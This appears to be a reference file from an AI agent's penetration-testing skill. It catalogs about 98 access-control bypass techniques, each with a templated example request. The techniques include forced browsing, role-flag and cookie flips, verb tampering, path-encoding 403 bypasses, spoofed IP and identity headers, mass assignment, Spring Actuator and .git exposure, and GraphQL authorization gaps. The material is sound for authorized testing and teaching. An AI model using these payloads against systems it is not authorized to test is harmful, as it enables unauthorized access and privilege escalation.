# Access-Control Technique Catalog (80+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete request and
when to use it. Grouped §A–§J. Foundation is PortSwigger (Access control); advanced entries
draw on HackTricks (403/401 bypass), PayloadsAllTheThings, OWASP API Top 10, Spring/Tomcat
research, and real bounty/CVE writeups. This is the **function-level / privilege** sibling of
`../idor` — for object-level (BOLA) ID swapping, decoding, and enumeration, use that skill;
entries here cross-reference it rather than repeat it. Replace destructive actions and real
targets with read-only PoCs, `‹placeholders›`, and your own test accounts.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha/parser-quirk · `★` high-signal.

> **Count check:** §A 8 · §B 10 · §C 12 · §D 8 · §E 16 · §F 12 · §G 10 · §H 8 · §I 8 ·
> §J 6 = **98** distinct techniques. Pick by shape (`01`) and surface (`02`); full detail in
> `04` (url/param), `05` (header/403), `06` (privesc).

---

## §A — Discovery & confirmation primitives

The tests that *prove* a control is broken. Hold the action fixed; vary the identity.

**▸ A1. Low-priv replay ★.** Capture a privileged request, resend it with a low-priv
session. `200` + action performed = BFLA.
```http
# captured as admin:
POST /api/admin/users/9/role HTTP/1.1
Cookie: session=‹LOW-PRIV-SESSION›
Content-Type: application/json

{"role":"admin"}
```

**▸ A2. Anonymous replay.** Same, with no cookie/token at all — tests "authenticated but
unauthorized" vs "no auth required."
```http
GET /admin/users HTTP/1.1
# (no Cookie / Authorization header)
```

**▸ A3. Baseline-diff confirmation ★.** Capture the *same* action as a legit high-priv
account you control; diff its response against the low-priv replay. Identical privileged
body = confirmed, not a decoy.

**▸ A4. Decoy-200 check ⚑.** A `200` that renders "Access denied" is *enforced*. Grep the
body for the privileged data/marker, not the status code.
```http
HTTP/1.1 200 OK        ← status lies; body = "You are not authorized"
```

**▸ A5. Redirect-body leak.** A `302 → /login` whose body still contains the target data =
broken AC (the app computed the data before deciding to redirect).
```http
GET /myaccount?id=456 HTTP/1.1      → 302 Location: /login  (+ admin data in body)
```

**▸ A6. Role-matrix sweep ★.** Replay the entire proxy history under each identity with Burp
**Autorize**/**Auth Analyzer** (`09`); every "green/bypassed" row is a candidate.

**▸ A7. Differential status mapping.** For a path, record status as anon / low / high. A
path that is `403` to low but `200` to high is the guarded target to attack with §D–§F; a
path `200` to *all three* that *should* be gated is already broken.

**▸ A8. OPTIONS/Allow enumeration.** `OPTIONS` reveals verbs the route accepts — pick an
unguarded one for §D.
```http
OPTIONS /api/users/9 HTTP/1.1        → Allow: GET, PUT, DELETE
```

---

## §B — Forced browsing to unprotected functionality (BFLA reach)

Request privileged functionality directly; don't assume URL = privilege
([OWASP API5](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/)).

**▸ B1. Direct admin-root request ★.** Browse straight to the panel.
```http
GET /admin HTTP/1.1          GET /administrator HTTP/1.1      GET /manage HTTP/1.1
```

**▸ B2. Direct privileged-action request ★.** Skip the panel, call the action.
```http
GET  /admin/deleteUser?username=‹you› HTTP/1.1
POST /admin/createUser HTTP/1.1
```

**▸ B3. "Obscure" admin URL from JS.** Use the unguessable path leaked client-side.
```http
GET /administrator-panel-yb556 HTTP/1.1      # path lifted from a JS bundle, not guessed
```

**▸ B4. robots.txt / sitemap harvest.** Disallowed paths are a map of sensitive routes.
```http
GET /robots.txt HTTP/1.1     GET /sitemap.xml HTTP/1.1
```

**▸ B5. Wordlist forced browse ★.** Fuzz with an authz wordlist as a low-priv identity (`09`).
```bash
feroxbuster -u https://‹t› -w raft-medium-words.txt -H "Cookie: session=‹LOW›"
```

**▸ B6. Old/parallel API version.** The pre-fix route survives.
```http
POST /api/v3/users/9/role 403   →   POST /api/v1/users/9/role 200
```

**▸ B7. Internal/mobile/beta route.** Alternate route families skip the guard.
```http
GET /internal/users/all      GET /api/mobile/admin/config      GET /beta/export_all
```

**▸ B8. Export / bulk / download endpoint.** Guarded UI, unguarded data route.
```http
GET /api/users/export_all HTTP/1.1          GET /reports/all.csv HTTP/1.1
```

**▸ B9. Secondary/derived action.** The "print/preview/share/email-copy" variant skips authz.
```http
GET /invoice/1024/print       GET /doc/1024/download       GET /account/preview?id=456
```

**▸ B10. Swagger/OpenAPI-driven replay ★.** Pull the spec, replay every admin operation it
documents as a low-priv user.
```http
GET /v3/api-docs HTTP/1.1    GET /swagger-ui/index.html HTTP/1.1
```

---

## §C — Parameter & cookie-based access control

The role/privilege is read from something the client controls. Flip it. Full detail in `04`.

**▸ C1. Role query param ★.** Append the privilege the server trusts.
```http
GET /login/home.jsp?admin=true HTTP/1.1
GET /login/home.jsp?role=1 HTTP/1.1          # PortSwigger lab shapes
```

**▸ C2. Boolean/role flag flip.** Toggle the common flags.
```
?isAdmin=true    ?is_admin=1    ?admin=1    ?is_staff=true    ?superuser=1    ?verified=true
```

**▸ C3. Numeric role/level bump.** Increment the privilege integer.
```
?role=0→?role=1   ?access_level=1→?access_level=9   ?user_level=user→admin   ?tier=free→enterprise
```

**▸ C4. Hidden form-field submit ★.** Send a hidden/`disabled` field the UI omits.
```http
POST /account/update HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=x&role=admin&account_type=staff          # role/account_type were hidden fields
```

**▸ C5. Add a privilege key to JSON (mass-assign) ★.** Extend a body the server binds (`06`).
```json
{"username":"x","email":"x@t","role":"admin","isAdmin":true,"groupId":1}
```

**▸ C6. Unsigned role cookie flip ★.** The role rides in a cookie the server reads back.
```http
Cookie: session=‹…›; Admin=true
Cookie: role=admin; usertype=1; level=9
```

**▸ C7. Forgeable "identity" param.** Act as another/privileged user via an id param the app
infers from, instead of the session.
```http
GET /api/profile?user_id=‹admin-id›           # app honors the param over the session
```
(When this targets a specific *object* rather than a function, see `../idor`.)

**▸ C8. Debug/feature toggle param.** Unlock privileged behavior/data.
```
?debug=1    ?debug=true    ?test=1    ?preview=1    ?admin=1    ?edit=true    ?internal=1
```

**▸ C9. Parameter pollution on the role ★.** Duplicate the param; guard and app pick
different occurrences.
```http
POST /account/update   role=user&role=admin
GET  /x?role=user&role=admin                   # PHP→last, ASP→concat, Express→array
```

**▸ C10. Null/empty/remove the restricting param.** Dropping a `?readonly=1`/`?role=user`
sometimes defaults to full privilege.
```http
GET /account/update            # omit the param the UI always sends
?role=       ?permissions[]=
```

**▸ C11. Type-juggle the privilege field ⚑.** A shallow validator passes a different type
the back-end coerces to "truthy/admin."
```json
{"isAdmin":"true"}  {"isAdmin":1}  {"role":["admin"]}  {"role":{"name":"admin"}}  {"admin":[]}
```

**▸ C12. JWT claim tamper (unverified/weak).** Flip a role/scope claim when the signature
isn't checked (alg=none, weak secret) — full treatment in `../jwt` when built.
```
{"sub":"me","role":"admin","scope":"admin:all","tenant":"‹other›"}
```

---

## §D — HTTP verb / method tampering

Read, write, and delete are separate code paths; guards are applied unevenly. Full ladder in
`04`/`05`.

**▸ D1. Verb swap on a guarded path ★.** The `GET` is guarded; try the rest.
```http
GET    /api/user/9   403
POST   /api/user/9   ?         PUT /api/user/9   ?        PATCH /api/user/9   ?
DELETE /api/user/9   ?         HEAD /api/user/9   ?        (HEAD may run GET minus the filter)
```

**▸ D2. Method on a policy keyed to one verb.** A rule like `DENY POST /admin/deleteUser`
ignores `GET`.
```http
GET /admin/deleteUser?username=‹you› HTTP/1.1        # policy only blocked POST
```

**▸ D3. Method-override header ★.** The edge blocks the real verb; override it downstream.
```http
POST /api/user/9 HTTP/1.1
X-HTTP-Method-Override: DELETE          # also X-Method-Override, X-HTTP-Method
```

**▸ D4. Method-override param.** Same, via body/query.
```http
POST /api/user/9?_method=DELETE HTTP/1.1          # Rails/Laravel _method
```

**▸ D5. Arbitrary/invented method ⚑.** Non-standard methods sometimes route to a default
handler with no filter.
```http
FOO /admin/users HTTP/1.1          HACK /admin/users HTTP/1.1
```

**▸ D6. TRACE / OPTIONS / CONNECT probing.** Rarely-guarded verbs; `TRACE` can reflect
proxy-added headers (recon), `OPTIONS` leaks `Allow`.
```http
TRACE /admin HTTP/1.1          OPTIONS /admin HTTP/1.1
```

**▸ D7. Case-variant method ⚑.** Some stacks match the verb case-sensitively in the guard
but not in the router.
```http
get /admin HTTP/1.1          Post /admin/deleteUser HTTP/1.1
```

**▸ D8. HTTP/1.0 / version downgrade with verb.** Older parsing path may skip the filter.
```http
GET /admin HTTP/1.0
```

---

## §E — Path & URL normalization (401/403 bypass)

The route matcher and the authz filter disagree on the canonical path — put your request on
the side that isn't checked ([HackTricks](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses);
[PortSwigger](https://portswigger.net/web-security/access-control)). Full set + payload list in
`05`/`08`. Use `curl --path-as-is` so the client doesn't normalize for you.

**▸ E1. Case variation ★.** Filter matches `/admin`; router is case-insensitive.
```http
GET /ADMIN/DELETEUSER        GET /Admin/deleteUser        GET /aDmIn
```

**▸ E2. Trailing slash / no slash.** `/admin` vs `/admin/` are distinct to many matchers.
```http
GET /admin/          GET /admin/deleteUser/
```

**▸ E3. Trailing dot / dot-slash.** Appended `.`/`/.`  canonicalizes back post-filter.
```http
GET /admin/.         GET /admin/./         GET /secret/.
```

**▸ E4. Double / multiple slashes.** `//` confuses prefix matching.
```http
GET //admin          GET /admin//deleteUser          GET ////admin
```

**▸ E5. Encoded dot `%2e` ★.** `/%2e/admin` decodes to `/./admin` after the filter.
```http
GET /%2e/admin          GET /admin/%2e          GET /%2eadmin
```

**▸ E6. Encoded slash `%2f`.** The filter sees `%2f`; the app decodes to `/`.
```http
GET /admin%2f          GET /admin%2fdeleteUser          GET %2fadmin
```

**▸ E7. Double-encoded `%252e` / `%252f` ★.** Proxy decodes once, app decodes twice.
```http
GET /%252e/admin          GET /admin%252fdeleteUser
```

**▸ E8. Dot-dot-semicolon `/..;/` (Tomcat) ★.** Proxy passes `..;` literally; Tomcat treats
`;` as a path-param delimiter and normalizes to `/../`, reaching blocked paths
([Invicti](https://www.invicti.com/web-application-vulnerabilities/tomcat-path-traversal-via-reverse-proxy-mapping)).
```http
GET /public/..;/admin/deleteUser          GET /..;/admin
```

**▸ E9. Matrix / path parameter `;` (Tomcat/Spring) ★.** Inject a semicolon segment the
router strips but the filter doesn't.
```http
GET /admin;/          GET /admin;foo=bar          GET /;/admin          GET /.;/admin
```

**▸ E10. Spring suffix match `.anything` ⚑.** Pre-Spring-5.3 `useSuffixPatternMatch` maps
`/admin/deleteUser.x` to the controller while the authz pattern misses it.
```http
GET /admin/deleteUser.json          /admin/deleteUser.html          /admin/deleteUser.x
```

**▸ E11. Path-traversal into the target.** Reach the guarded path from an allowed prefix.
```http
GET /allowed/../admin          GET /static/..%2fadmin          GET /js/%2e%2e/admin
```

**▸ E12. Unicode / overlong slash ⚑.** A fullwidth slash `%ef%bc%8f` decodes to `/` on some
stacks, dodging the ASCII path check ([HackTricks](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses)).
```http
GET /%ef%bc%8fadmin          GET /admin%c0%af          GET /admin%e2%80%8b   (zero-width)
```

**▸ E13. Whitespace / control suffix.** Tab/space/CR appended may be trimmed by the router
only.
```http
GET /admin%09          GET /admin%20          GET /admin%0d          GET /admin%00  (null)
```

**▸ E14. Fragment / empty-query truncation ⚑.** `#`/`?` ends the path for the filter but not
for the server after decoding.
```http
GET /admin#          GET /admin?          GET /admin%23
```

**▸ E15. Extension swap / static-ish path.** Make the privileged path look like a public
static asset the gateway allowlists.
```http
GET /admin/users.json          GET /admin/../static/../admin          GET /admin;.css
```

**▸ E16. IIS/.NET quirks ⚑.** Backslash and `::$DATA` reach the handler past some filters.
```http
GET /admin\          GET /admin/web.config::$DATA          GET /admin%5c
```

---

## §F — Routing, identity & IP header bypass

The front end/gateway authorizes on the request line or a trusted header; override what the
back end actually routes/trusts on ([HackTricks](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses)).
Full set in `05`.

**▸ F1. `X-Original-URL` override ★.** Front-end authorizes `/`; back-end routes the header.
```http
GET / HTTP/1.1
X-Original-URL: /admin/deleteUser
```

**▸ F2. `X-Rewrite-URL` override ★.** Same mechanism, different header (Spring/Tomcat).
```http
GET / HTTP/1.1
X-Rewrite-URL: /admin/deleteUser
```

**▸ F3. Other path-override headers.** Try the family.
```http
X-Original-URL:/admin   X-Override-URL:/admin   X-Forwarded-Path:/admin   X-Rewrite-Path:/admin
```

**▸ F4. Split path between line and header.** Benign path in the line, real target in the
header (or vice-versa) so each component sees a different URL.
```http
GET /public HTTP/1.1
X-Original-URL: /admin
```

**▸ F5. `X-Forwarded-For: 127.0.0.1` for internal-only ★.** Spoof source IP for "internal
network only" gates.
```http
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
```

**▸ F6. IP-spoof header spray.** Try the whole family set to loopback/internal.
```http
X-Forwarded-For: 127.0.0.1      X-Real-IP: 127.0.0.1      X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1          X-Remote-Addr: 127.0.0.1  X-Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1       Client-IP: 127.0.0.1      X-ProxyUser-Ip: 127.0.0.1
Cluster-Client-IP: 127.0.0.1    Forwarded: for=127.0.0.1  Forwarded-For: 127.0.0.1
```

**▸ F7. `X-Custom-IP-Authorization: 127.0.0.1` ★.** App-specific header some stacks honor
directly for admin access.
```http
GET /admin HTTP/1.1
X-Custom-IP-Authorization: 127.0.0.1
```

**▸ F8. `Host`/`X-Forwarded-Host` to internal ★.** "Admin only from this host" gates.
```http
GET /admin HTTP/1.1
Host: localhost
X-Forwarded-Host: localhost         # or the internal admin vhost
```

**▸ F9. Identity/role header injection ★.** Mesh services trust gateway-injected identity
you can set if you reach the service directly or the gateway doesn't strip it.
```http
X-User-Id:‹admin›   X-User:admin@t   X-Role:admin   X-Roles:admin   X-Is-Admin:true
X-Forwarded-User:admin   X-Forwarded-Groups:admin   X-Auth-Request-User:admin   X-Remote-User:admin
```

**▸ F10. Tenant/org header spoof ★.** Cross the tenant boundary via a trusted header (`06`).
```http
X-Tenant-Id: ‹otherOrg›      X-Org-Id: 2      X-Account-Id: ‹other›      X-Workspace: ‹other›
```

**▸ F11. Referer allowlist forge ★.** Access gated on `Referer` "looking internal."
```http
GET /admin/deleteUser?username=‹you› HTTP/1.1
Referer: https://‹t›/admin
```

**▸ F12. Origin / custom "internal" marker.** Forge whatever header the gate trusts.
```http
Origin: https://‹t›      X-Internal: true      X-From-Gateway: true
```

---

## §G — Privilege escalation & mass assignment

Turn access into *elevated* access. Full detail in `06`.

**▸ G1. Mass-assign role on self-service update ★.** Add the privileged field to your own
profile/update ([OWASP WSTG](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/20-Testing_for_Mass_Assignment)).
```http
PATCH /api/me HTTP/1.1
{"displayName":"x","role":"admin"}      # or isAdmin:true, is_staff:true, permissions:["*"]
```

**▸ G2. Mass-assign at registration ★.** Signup binds extra fields before any admin exists
to stop you.
```http
POST /api/register   {"email":"x@t","password":"x","role":"admin","emailVerified":true}
```

**▸ G3. Mass-assign group/tenant/owner.** Move yourself into a privileged group or seize
ownership.
```json
{"groupId":1,"team":"admins","ownerId":"‹me›","tenant_id":"‹target›"}
```

**▸ G4. Mass-assign business flags.** Flip value-bearing fields (price, balance, plan,
verified, approved).
```json
{"price":0,"balance":999999,"plan":"enterprise","verified":true,"approved":true}
```

**▸ G5. Horizontal→vertical pivot ★.** Use a horizontal break to land on an *admin's*
account, then reset their creds / ride their session (`06`, `../idor` for the id swap).
```http
GET /myaccount?id=‹admin-id›          → then POST a password reset for that account
```

**▸ G6. Role-change-other endpoint abuse (BFLA).** The "change a user's role" admin function
isn't role-checked — set your own to admin.
```http
POST /api/admin/users/‹me›/role   {"role":"admin"}
```

**▸ G7. Self-approve / self-grant.** Approve your own elevation request when the approver
role isn't re-checked on the transition.
```http
POST /api/requests/‹id›/approve          # submitted and approved by the same low-priv user
```

**▸ G8. Impersonation / "act as" abuse ★.** A support/admin impersonation feature reachable
without the admin role → become any user.
```http
POST /api/impersonate   {"user_id":"‹admin›"}        GET /admin/login-as/‹admin›
```

**▸ G9. Invite/member with elevated role.** Invite yourself (or a new account) straight into
an admin/owner role or another org.
```http
POST /api/invites   {"email":"‹you›","role":"owner","org_id":"‹target›"}
```

**▸ G10. Import/restore/bulk feature.** CSV/JSON import that sets fields the UI won't — import
a user record with `role=admin`, or restore a backup you craft.
```http
POST /api/users/import   (CSV row:  email,role\n you@t,admin)
```

---

## §H — Multi-step, context, tenant & workflow

**▸ H1. Final-step skip ★.** Guards on steps 1–2, not the confirming `POST`; send it directly
([PortSwigger](https://portswigger.net/web-security/access-control)).
```http
POST /admin/users/update/confirm   {"username":"‹you›","role":"admin"}
```

**▸ H2. Step reorder / replay.** Submit steps out of order or replay a completed step to reach
a state you shouldn't.
```http
POST /checkout/confirm {"orderId":‹id›}       # without the owner-checked earlier steps
```

**▸ H3. Reuse an early-step token in a later unguarded step (second-order).** A token/id
issued at a checked step is trusted later without re-checking (cross-ref `../idor` §second-
order).

**▸ H4. Context/state violation.** Perform a state-forbidden action because the guard is
stateless (modify cart after payment; edit a submitted/approved record).
```http
POST /cart/items   {...}          # after /checkout/complete
```

**▸ H5. Tenant-id swap in body/path ★.** Operate on another org by changing its identifier.
```http
POST /api/orgs/‹otherOrg›/members   {"email":"‹you›","role":"admin"}
```

**▸ H6. Shared-resource not tenant-scoped.** A resource id that resolves across tenants
(report/file/template) returns another tenant's data despite your scoped session.
```http
GET /api/reports/‹id›          # id global, not scoped to your org
```

**▸ H7. Cross-tenant via sub-resource.** The parent is tenant-checked but a nested route
isn't.
```http
GET /api/orgs/‹mine›/projects/‹other-org-project-id›/secrets
```

**▸ H8. Workflow role-downgrade acceptance.** A "request lower access then it's auto-granted"
flow that also accepts a request for *higher* access.
```http
POST /api/access-requests   {"level":"admin","auto_approve":true}
```

---

## §I — Platform / infrastructure-level access control

Often unauthenticated and the highest impact. Full detail in `05`/`08`; impact in `07`.

**▸ I1. Spring Actuator env/secrets ★.** Read config incl. credentials.
```http
GET /actuator/env HTTP/1.1          GET /env HTTP/1.1  (pre-2.x)
```

**▸ I2. Spring Actuator heapdump ★.** Download memory → sessions, tokens, creds
([Wiz](https://www.wiz.io/blog/spring-boot-actuator-misconfigurations)).
```http
GET /actuator/heapdump HTTP/1.1
```

**▸ I3. Spring Actuator → RCE.** Writable `env` + refresh, or `jolokia`/`gateway`, to code
exec ([Veracode](https://veracode.com/blog/research/exploiting-spring-boot-actuators)).
```http
POST /actuator/env   {"name":"‹prop›","value":"‹payload›"}      then POST /actuator/refresh
```

**▸ I4. `.git` / VCS exposure ★.** Dump source + secrets.
```http
GET /.git/HEAD HTTP/1.1          # then: git-dumper http://‹t›/.git/ out/
```

**▸ I5. `.env` / config exposure.** Read env/config files served statically.
```http
GET /.env          GET /config.php.bak          GET /WEB-INF/web.xml
```

**▸ I6. Debug console / tracebacks.** Reach an interactive or verbose debug surface.
```http
GET /h2-console          GET /__debug__          GET /phpinfo.php          GET /server-status
```

**▸ I7. Swagger/GraphiQL exposed.** Interactive admin API playground reachable
unauthenticated (enumerate + fire).
```http
GET /swagger-ui/          GET /graphiql          GET /v3/api-docs
```

**▸ I8. Reverse-proxy allowlist bypass to origin.** Use §E8/§E9 normalization to reach a path
the proxy was configured to block but the origin serves.
```http
GET /public/..;/manager/html HTTP/1.1          # Tomcat manager past the proxy allowlist
```

---

## §J — GraphQL & API-specific authorization

Resolver-level gaps and batching defeat per-request checks
([OWASP GraphQL Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)).

**▸ J1. Field-level authz gap ★.** The object is readable; a sensitive *field* isn't
re-checked, so request it directly.
```graphql
query { me { id email role apiKey auditLog } }     # apiKey/auditLog never shown in UI
```

**▸ J2. Nested-resolver gap.** Top-level resolver checks access; a nested one doesn't.
```graphql
query { organization(id:"‹mine›"){ members { paymentMethods { number } } } }
```

**▸ J3. Alias/batch to defeat per-request middleware ★.** Many operations in one request;
middleware runs once.
```graphql
mutation { a:promote(user:"‹me›",role:admin){ok} b:promote(user:"x",role:admin){ok} }
```

**▸ J4. Mutation missing ownership/role check.** `updateUser(id,data)` that doesn't verify
caller owns `id` or holds the role.
```graphql
mutation { updateUser(id:"‹admin›", data:{role:ADMIN}){ id role } }
```

**▸ J5. Introspection / field-suggestion schema leak.** Enumerate admin ops even with
introspection "off" via suggestion errors.
```graphql
query { __schema { mutationType { fields { name } } } }
# or trigger "Did you mean ...": query { adminn }   → leaks "admin"
```

**▸ J6. Operation-name / directive confusion.** Send a query as a mutation (or use `@skip`/
`@include`) so a name-based guard misfires.
```graphql
query doAdminThing { deleteUser(id:"x"){ ok } }     # guard keyed on "mutation"
```

---

## Choosing fast

- Function reachable at all? → §B (forced browse) + §A (confirm).
- Role rides in the request? → §C (param/cookie), §F9–F12 (header/role).
- Blocked by 401/403? → §D (verb) → §E (path) → §F (routing/IP/Referer) — in that order (`05`).
- Want elevation, not just reach? → §G (mass assign / pivot), §H (workflow/tenant).
- It's GraphQL/an API? → §J and `02` schema mining.
- Framework/infra endpoint? → §I and `08`.
- It's really an *object* you're swapping, not a function? → **`../idor`**.
